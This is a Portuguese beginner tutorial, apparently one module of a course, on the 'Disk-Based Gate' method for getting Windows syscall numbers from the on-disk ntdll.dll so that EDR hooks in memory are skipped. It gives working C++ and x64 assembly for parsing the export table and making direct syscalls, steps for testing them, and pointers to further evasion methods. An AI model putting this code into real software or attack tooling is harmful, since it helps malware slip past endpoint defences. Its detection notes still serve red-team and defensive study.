# 📘 4.6 — Recuperação de SSN Baseada em Disco (Disk-Based Gate) — Nível Iniciante

> **Objetivo:** Entender o que é a recuperação de SSN baseada em disco, por que ela é mais robusta que o Hell's Gate e o Halo's Gate, como ler a `ntdll.dll` do disco e extrair o SSN do stub em disco. Escrito para quem nunca ouviu falar de SSN, de stub ou de EAT.

---

## 🧩 1. O Conceito (com suas palavras)

Nos módulos 4.4 e 4.5, você viu o **Hell's Gate** (lê o SSN do stub na memória) e o **Halo's Gate** (procura um stub vizinho limpo quando o alvo está hookado). Ambos têm um problema: **dependem da memória**.

O **Disk-Based Gate** resolve isso de forma **radical**: em vez de ler o SSN da `ntdll.dll` **em memória** (que pode estar hookada pelo EDR), ele lê o SSN da `ntdll.dll` **do disco** (`C:\Windows\System32\ntdll.dll`). O arquivo em disco **nunca é alterado** pelo EDR — ele sempre contém os stubs originais compilados pela Microsoft, com o SSN no offset padrão.

**Por que isso é melhor?**
Porque **não depende** de nenhum stub de memória estar limpo. O EDR pode hookar **todos** os stubs em memória, mas o arquivo em disco **continua limpo**. O Disk-Based Gate **sempre** consegue o SSN, sem verificação de padrão, sem busca de vizinhos, sem cadeia de fallback.

**Analogia:** Imagine que você precisa do número do prato de um restaurante, mas o cardápio na mesa (memória) está **rasurado** (hookado). O Hell's Gate lê o cardápio rasurado (falha). O Halo's Gate pergunta ao prato ao lado (pode falhar se todos estiverem rasurados). O Disk-Based Gate vai até a **cozinha** e lê o **cardápio original** (o arquivo em disco), que nunca é rasurado.

---

## 🧠 2. A Lógica: Como o Disk-Based Gate Funciona (Passo a Passo)

### 2.1 O Arquivo em Disco é Sempre Limpo

Cada EDR que usa hooks embutidos modifica a `ntdll` **na memória** (a cópia carregada no espaço de endereço do processo). O arquivo em disco (`C:\Windows\System32\ntdll.dll`) **nunca é alterado**. Ele sempre contém os stubs originais compilados pela Microsoft, com o SSN no offset padrão.

### 2.2 O Layout do Stub em Disco

O stub em disco é sempre:

```
Offset  Bytes           Instruction
[0]     4C 8B D1        mov r10, rcx
[3]     B8              mov eax, <SSN>
[4-5]   XX 00           SSN (WORD, little-endian)
[6-7]   00 00
[8-9]   0F 05           syscall
[10]    C3              ret
```

O SSN está no **offset +4** do stub (dois bytes, little-endian). A leitura é `*(PWORD)(pStub + 4)`.

### 2.3 O Problema do RVA → File Offset

Um arquivo PE em disco armazena os dados das seções em **`PointerToRawData`** (offsets no arquivo). Quando o carregador mapeia o PE na memória, ele coloca cada seção em **`VirtualAddress`** (RVAs). Esses dois valores são **diferentes**.

**A conversão crítica:** qualquer RVA do EAT deve ser convertido para **file offset** antes de ser usado com o buffer do disco. Sem essa conversão, a leitura retorna dados inválidos ou causa uma violação de acesso.

**A função `RvaToPtr`** faz essa conversão:
```cpp
PVOID RvaToPtr(PBYTE pBase, DWORD dwRva) {
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBase;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBase + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSection = IMAGE_FIRST_SECTION(pNt);

    for (i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        dwStart = pSection[i].VirtualAddress;
        dwEnd = dwStart + pSection[i].SizeOfRawData;
        if (dwRva >= dwStart && dwRva < dwEnd)
            return pBase + pSection[i].PointerToRawData + (dwRva - dwStart);
    }
    return NULL;
}
```

**O que cada linha faz:**
- `pDos`, `pNt`, `pSection` → os cabeçalhos PE.
- `for (i = 0; i < ...->NumberOfSections; i++)` → percorre cada seção.
- `dwStart = pSection[i].VirtualAddress;` → o RVA inicial da seção.
- `dwEnd = dwStart + pSection[i].SizeOfRawData;` → o RVA final.
- `if (dwRva >= dwStart && dwRva < dwEnd)` → verifica se o RVA está dentro da seção.
- `return pBase + pSection[i].PointerToRawData + (dwRva - dwStart);` → converte o RVA para file offset.

---

## 💻 3. O Código: Disk-Based Gate (Linha por Linha)

Aqui estão as funções essenciais do curso, explicadas linha por linha.

### 3.1 `GetVxTableEntry` — Lê o SSN do Disco

```cpp
BOOL GetVxTableEntry(PVX_TABLE_ENTRY pEntry) {
    char szPath[MAX_PATH];
    GetSystemDirectoryA(szPath, MAX_PATH);
    lstrcatA(szPath, "\\ntdll.dll");

    HANDLE hFile = CreateFileA(szPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    DWORD dwSize = GetFileSize(hFile, NULL);
    PBYTE pBuf = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwSize);
    DWORD dwRead;
    ReadFile(hFile, pBuf, dwSize, &dwRead, NULL);
    CloseHandle(hFile);

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pBuf;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)(pBuf + pDos->e_lfanew);
    DWORD dwExportRva = pNt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY pExport = (PIMAGE_EXPORT_DIRECTORY)RvaToPtr(pBuf, dwExportRva);

    PDWORD pNames = (PDWORD)RvaToPtr(pBuf, pExport->AddressOfNames);
    PDWORD pFuncs = (PDWORD)RvaToPtr(pBuf, pExport->AddressOfFunctions);
    PWORD pOrdinals = (PWORD)RvaToPtr(pBuf, pExport->AddressOfNameOrdinals);

    for (DWORD i = 0; i < pExport->NumberOfNames; i++) {
        PCHAR pName = (PCHAR)RvaToPtr(pBuf, pNames[i]);
        if (djb2((PBYTE)pName) != pEntry->dwHash) continue;

        PBYTE pStub = (PBYTE)RvaToPtr(pBuf, pFuncs[pOrdinals[i]]);
        pEntry->wSystemCall = *(PWORD)(pStub + 4);

        HeapFree(GetProcessHeap(), 0, pBuf);
        return TRUE;
    }

    HeapFree(GetProcessHeap(), 0, pBuf);
    return FALSE;
}
```

**O que cada linha faz:**
- `GetSystemDirectoryA(szPath, MAX_PATH)` → obtém o caminho do System32 (`C:\Windows\System32`).
- `lstrcatA(szPath, "\\ntdll.dll")` → anexa `\ntdll.dll`.
- `CreateFileA` → abre o arquivo `ntdll.dll` em disco.
- `GetFileSize` → obtém o tamanho do arquivo.
- `HeapAlloc` → aloca um buffer na heap.
- `ReadFile` → lê o arquivo para o buffer.
- `CloseHandle` → fecha o arquivo.
- `pDos`, `pNt` → os cabeçalhos PE do buffer.
- `dwExportRva` → o RVA do Export Directory.
- `pExport` → o ponteiro para o Export Directory (convertido via `RvaToPtr`).
- `pNames`, `pFuncs`, `pOrdinals` → as três tabelas do EAT (convertidas via `RvaToPtr`).
- `for (DWORD i = 0; i < pExport->NumberOfNames; i++)` → percorre cada nome de função.
- `pName = (PCHAR)RvaToPtr(pBuf, pNames[i]);` → obtém o nome da função.
- `if (djb2((PBYTE)pName) != pEntry->dwHash) continue;` → compara o hash.
- `pStub = (PBYTE)RvaToPtr(pBuf, pFuncs[pOrdinals[i]]);` → obtém o ponteiro para o stub (convertido).
- `pEntry->wSystemCall = *(PWORD)(pStub + 4);` → lê o SSN do offset 4.
- `HeapFree` → libera o buffer.
- `return TRUE;` → sucesso.

### 3.2 `HellsGate` e `HellDescent` (Assembly x64)

```asm
HellsGate PROC
    mov [wSystemCall], cx
    ret
HellsGate ENDP

HellDescent PROC
    mov r10, rcx
    movzx eax, [wSystemCall]
    syscall
    ret
HellDescent ENDP
```

**O que cada linha faz:**
- `HellsGate`: `mov [wSystemCall], cx` → armazena o SSN (os 16 bits menos significativos de `rcx`) na variável global `wSystemCall`.
- `HellDescent`: `mov r10, rcx` → salva o primeiro argumento em `r10` (convenção NT).
- `movzx eax, [wSystemCall]` → carrega o SSN em `EAX` com **extensão de zeros** (evita que os 16 bits superiores de `EAX` contenham lixo).
- `syscall` → executa a transição para o kernel.
- `ret` → retorna.

**Atenção:** o `movzx` (extensão com zeros) é importante: um `mov ax, [wSystemCall]` deixaria os 16 bits superiores de `EAX` com qualquer valor anterior, potencialmente corrompendo o SSN passado para o kernel.

### 3.3 Padrão de Uso

```cpp
HellsGate(Table.NtAllocateVirtualMemory.wSystemCall);
status = HellDescent(
    GetCurrentProcess(), &pAlloc, 0, &szAlloc,
    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE
);
```

**O que cada linha faz:**
- `HellsGate(...)` → armazena o SSN.
- `HellDescent(...)` → executa a syscall com os argumentos.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio, com o assembly x64).
2. **Rode** o programa. Ele deve ler a `ntdll.dll` do disco, encontrar a função pelo hash, e imprimir o SSN recuperado.
3. **Compare** o SSN com o valor esperado (via x64dbg, desmontando a `NtAllocateVirtualMemory` em memória).
4. **Conclusão:** Se o SSN recuperado bate com o valor esperado, você **entendeu** o Disk-Based Gate.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **`CreateFileA` falha:** verifique se o caminho está correto (`C:\Windows\System32\ntdll.dll`).
- **`RvaToPtr` retorna `NULL`:** verifique se o RVA está dentro de alguma seção. Se não estiver, a conversão falha.
- **O SSN recuperado está errado:** verifique se o offset `+4` está correto. O layout do stub pode variar em versões muito antigas do Windows.
- **O EDR vê:** abrir a `ntdll.dll` do sistema para leitura a partir de um processo que **não é do sistema** é **incomum**. Os minifiltros do sistema de arquivos registram isso. O padrão `GetSystemDirectoryA` + caminho `ntdll` é um **indicador conhecido**. Além disso, o **endereço de retorno da syscall** (fora da `ntdll`) é uma falha de detecção que o Hell's Gate, o Halo's Gate e o Disk-Based Gate compartilham. O **RecycledGate** (lição anterior) resolve isso. Um minifiltro EDR que **bloqueia** `CreateFileA` ao arquivo `ntdll.dll` impede completamente essa técnica (raro, mas teoricamente possível).

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **RecycledGate:** estude como o RecycledGate resolve o problema do endereço de retorno da syscall (fazendo a syscall "parecer" vir da `ntdll`).
- **Indirect Syscalls:** estude como executar a `syscall` a partir do seu próprio código, mas com o endereço de retorno dentro da `ntdll` (para preservar a pilha de chamadas).
- **SysWhispers3:** estude a implementação de produção (gera o código assembly automaticamente).
- **Unhooking ntdll:** estude como "desvincular" a `ntdll` (mapear uma cópia nova do disco, ou restaurar os bytes originais).

